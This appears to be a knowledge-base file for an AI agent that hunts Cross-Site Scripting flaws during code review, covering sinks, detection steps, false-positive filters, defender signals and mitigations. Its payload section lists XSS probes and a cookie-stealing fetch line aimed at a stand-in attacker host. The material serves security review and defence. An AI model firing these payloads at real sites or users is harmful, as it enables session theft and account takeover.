---
name: sh-kb-xss
description: "Knowledge base for finding Cross-Site Scripting - reflected, stored, and DOM-based XSS. Use when hunting XSS or reviewing untrusted data rendered into HTML/JS/attributes/URLs without context-correct encoding, or sanitizer and framework escape-hatch misuse. CWE-79, OWASP A03:2021-Injection."
---

# Cross-Site Scripting (XSS) - Hunter Knowledge Base

Untrusted input is rendered into a page such that the browser executes it as script. Impact runs in the
victim's session/origin: session theft, action-on-behalf, credential capture, worming.

## Sub-classes
- **Reflected**: input echoed straight back in the response (needs a crafted link/request).
- **Stored**: input persisted then rendered to other users (worst - hits many victims, incl. admins). Includes
  "blind" stored XSS rendered only in back-office tools, log viewers, support consoles, exports and HTML emails.
- **DOM**: client JS writes attacker data into a dangerous DOM sink without encoding (server never sees it).

## Sources
Request params/body/headers/cookies/URL fragment (`location.hash`/`search`/`pathname`), `window.name`,
`postMessage` (handlers lacking an `event.origin` check), stored values (profile, comments, filenames,
`User-Agent`/`Referer` echoed into admin log views), `document.referrer`, any DB/API/third-party value that
was attacker-influenced, uploaded files served inline (SVG, HTML, XML).

## Sinks (grep targets)
- **Server templates (raw output)**: Jinja `| safe`, `{% autoescape false %}`, `Markup(`,
  `render_template_string` with input; Django `mark_safe`, `|safe`, `format_html` with unescaped args,
  `HttpResponse(user)`; ERB `raw`/`html_safe`, Rails `link_to user_url` (allows `javascript:`); Handlebars
  `{{{ }}}`; Laravel Blade `{!! !!}`; PHP `echo $_GET[..]` without `htmlspecialchars(..., ENT_QUOTES)`;
  Go `template.HTML(`/`template.JS(`/`template.URL(`/`text/template`; Thymeleaf `th:utext`; JSP `${param.x}`
  or `<%= %>` without `c:out`; ASP.NET `Html.Raw`, `Response.Write`, Blazor `MarkupString`; Express
  `res.send(`/`res.write(` with input and an HTML content type; Svelte `{@html}`.
- **DOM (JS)**: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `srcdoc`, `eval`,
  `setTimeout(str)`, `Function(`, `element.setAttribute('href'|'src', userUrl)`, `location = userStr`,
  `a.href = userStr`, `window.open(userStr)`, jQuery `.html()`/`.append(userStr)`/`$(userStr)`,
  React `dangerouslySetInnerHTML` and `href={userUrl}` (React does not block `javascript:`), Vue `v-html` and
  `:href`, Angular `bypassSecurityTrust*` and runtime-compiled templates, markdown renderers with raw HTML
  enabled (`marked`, `markdown-it` with `html: true`) whose output is not sanitized.
- **Attribute/JS context**: input into an inline event handler, `<script>` block (JSON inlined without
  escaping `<`/`</script>`), `href="javascript:"`, `style`, unquoted attribute values.

## Detection recipe
1. `graft grep "innerHTML|outerHTML|dangerouslySetInnerHTML|v-html|@html|\| ?safe|mark_safe|html_safe|raw\(|Html\.Raw|template\.(HTML|JS|URL)|document\.write|insertAdjacentHTML|th:utext|\{!!|bypassSecurityTrust|srcdoc" --json`.
2. Trace each sink back to an untrusted source (server: entry point; DOM: `location`/`postMessage`/stored API data).
3. Determine the **output context** (HTML body / attribute / JS / URL / CSS) - encoding must match context;
   a value HTML-encoded but placed in a JS or URL context is still vulnerable.
4. For stored data, find **every** place the value is rendered (other users' views, admin pages, emails, PDF/HTML
   exports); safe in one view does not mean safe in all.
5. For links built from data (`href`, `src`, `action`, redirects), check scheme allowlisting (`http`/`https`
   after parsing), not a prefix test.

## Payloads / PoC
- Probe: `<script>alert(1)</script>`, `"><img src=x onerror=alert(1)>`, `'-alert(1)-'` (JS string context),
  `javascript:alert(1)` (href), `<svg onload=alert(1)>`.
- DOM: `#<img src=x onerror=alert(1)>` in the fragment when `location.hash` flows to `innerHTML`.
- Note `<script>` inserted via `innerHTML` does not run; use event-handler payloads there.
- Stored PoC: submit payload via the storing endpoint; load the page that renders it as another user.
- Impact PoC (don't stop at alert): conceptually `fetch('//attacker/c?'+document.cookie)` shows session
  theft - describe the impact rather than firing it at real users.

## Variant hunting
- Grep the same raw sink or helper (`renderMarkdown`, `safeHtml`, `sanitize`) and all callers; confirm each
  caller's input is actually sanitized.
- Sibling views of the same data: list vs detail vs edit vs admin vs print/export vs email vs API-to-SPA.
- Sibling fields on the same model (name, bio, title, filename, error message, search term echoed on a 404).
- Other renderers of rich text, other places `location.*` or `postMessage` data is consumed, copy-pasted
  components, legacy pages beside the new framework, and error pages that echo the request path.

## False-positive filters
- Framework **auto-escaping** on by default (React `{value}`, Angular interpolation, Jinja/Django autoescape,
  ERB default, Razor, Blade `{{ }}`) with no raw sink -> safe. Only the raw sinks above bypass it.
- Output is HTML-encoded/sanitized (DOMPurify, `bleach.clean`, OWASP Java Encoder) **for the right context**,
  and nothing modifies the string after sanitizing (post-sanitize concatenation or re-parsing can mutate it).
- Value is a strict type (number/bool/enum) or a server-controlled constant.
- Response `Content-Type` is not HTML (JSON, plain text with `nosniff`) and is not rendered by a client sink.
- CSP that blocks inline script *reduces* impact but usually is not a full fix - still report, note CSP.
  A CSP with `unsafe-inline`, `unsafe-eval`, a JSONP/open-redirect-able allowed host, or no `base-uri` is weak.
- Self-XSS only (the victim must paste or type it into their own session) is low; say so.
- Evidence for a real finding: a path from an attacker-influenced value to a raw sink with the output
  context identified, and no context-matching encoder. Incomplete fixes that still count: blocklisting
  `<script>`, single-pass tag stripping, HTML-encoding into a JS/URL/unquoted attribute context, PHP
  `htmlspecialchars` without `ENT_QUOTES` on older versions (single quotes not encoded), sanitizer configs
  loosened with `ADD_TAGS`/`ADD_ATTR`/`ALLOW_UNKNOWN_PROTOCOLS`, scheme checks that miss case, whitespace or
  control characters (`java\tscript:`), sanitizing on write but rendering in a different context.

## CWE / OWASP / severity
CWE-79. OWASP A03:2021-Injection. Stored XSS in an authenticated app -> **high**; reflected needing a click
-> **medium/high**; DOM XSS per reachability. Admin-context stored XSS -> **critical**.

## Chaining hints
Stored XSS -> steal admin session -> reach admin features -> RCE/config change; XSS + CSRF-token theft ->
full state change; XSS -> keylog credentials -> `auth` takeover; `sqli`/`file-upload` write -> stored XSS.

## Detection signals (for defenders)
- **CSP violation reports** (`report-to`/`report-uri` endpoint; document URL, blocked URI, violated
  directive): inline-script, `eval`, or unknown-origin script violations on pages that never had them.
- **Web/proxy/WAF logs** (query string, POST body, `Referer`, response status): markup characters and event
  handler or `javascript:` strings in parameters, headers (`User-Agent`, `Referer`) and form fields, including
  encoded forms; a reflected value appearing unencoded in the response when response bodies are inspected.
- **Application/DB audit data**: stored fields (comments, profile, filenames) containing HTML tags or event
  attributes; scan new rows for markup in fields that should be plain text.
- **Session and API logs** after a victim views attacker content: the same session id used from a second
  IP or user agent; an admin session performing state-changing API calls (token fetch, user or role create,
  settings change) within seconds of loading a page that renders user content, with a mismatched `Referer`/`Origin`.
- **Egress/proxy logs for user browsers**: requests to unfamiliar domains carrying cookie or token-like
  query values right after a page load (exfiltration).
- **Behavior-based ideas**: (1) alert when a privileged session's request rate or API-path set changes
  abruptly after rendering a user-content view; (2) alert on sessions whose source IP or user agent changes
  mid-session for high-privilege accounts.
- ATT&CK: T1190 Exploit Public-Facing Application; T1539 Steal Web Session Cookie; T1185 Browser Session
  Hijacking; T1059.007 Command and Scripting Interpreter: JavaScript.

## Mitigation
Context-correct output encoding (prefer framework auto-escaping; avoid raw sinks); sanitize HTML with a
vetted library when rich text is required and keep it current; avoid `innerHTML`-style DOM sinks (use
`textContent`); allowlist URL schemes for links; serve uploads from a separate origin or with
`Content-Disposition: attachment`; add a strong CSP (nonces, no `unsafe-inline`) and consider Trusted Types
as defense-in-depth; set `HttpOnly` on session cookies.
